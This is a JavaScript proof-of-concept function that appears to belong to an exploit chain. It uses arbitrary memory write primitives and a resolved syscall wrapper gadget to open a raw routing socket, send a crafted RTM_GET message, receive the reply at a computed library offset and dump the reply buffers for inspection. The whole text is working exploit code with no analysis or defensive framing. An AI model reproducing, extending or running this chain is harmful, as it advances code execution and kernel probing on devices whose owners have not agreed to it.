// RTM_GET reply dump: same chain as probe22, richer POC_OUT.
function poc_run() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const msg = malloc(0x400);
  const reply = malloc(0x1000);
  const opt = malloc(16);
  const ts = malloc(0x10);
  write32(opt, 5);
  write64(ts, 0);
  write64(ts + 8, 10000000);

  const MSG_LEN = 0x1f0;
  write16(msg + 0, MSG_LEN);
  write8(msg + 2, 5);
  write8(msg + 3, 4);
  write32(msg + 12, 0x41);
  write32(msg + 20, 0x1234);
  write8(msg + 0x98, 0x58);
  write8(msg + 0x99, 2);
  write32(msg + 0x9c, 0x0100007f);
  write8(msg + 0xf0, 0xff);
  write8(msg + 0xf1, 28);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'rtm_000', addr: reply, length: 64 },
    { tag: 'rtm_100', addr: reply + 0x100, length: 64 },
    { tag: 'rtm_140', addr: reply + 0x140, length: 64 },
    { tag: 'rtm_180', addr: reply + 0x180, length: 64 },
    { tag: 'rtm_1c0', addr: reply + 0x1c0, length: 64 },
    { tag: 'rtm_200', addr: reply + 0x200, length: 64 },
    { tag: 'rtm_240', addr: reply + 0x240, length: 64 },
  ];

  return [
    { rax: SYSCALL.socket, address: native_context.targets.syscall_wrapper, args: [17, 3, 0], tag: 'rtm_socket' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 0xffff, 0x20, opt, 16], tag: 'rtm_sockopt' },
    { rax: SYSCALL.write, address: native_context.targets.syscall_wrapper, args: [5, msg, MSG_LEN], tag: 'rtm_write' },
    { rax: SYSCALL.nanosleep, address: native_context.targets.syscall_wrapper, args: [ts, 0], tag: 'rtm_sleep' },
    { address: base + 0x1cd70, args: [5, reply, 0x1000, 0x80, 0, 0], tag: 'rtm_recv_full' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
    { rax: SYSCALL.close, address: native_context.targets.syscall_wrapper, args: [5], tag: 'rtm_close' },
  ];
}
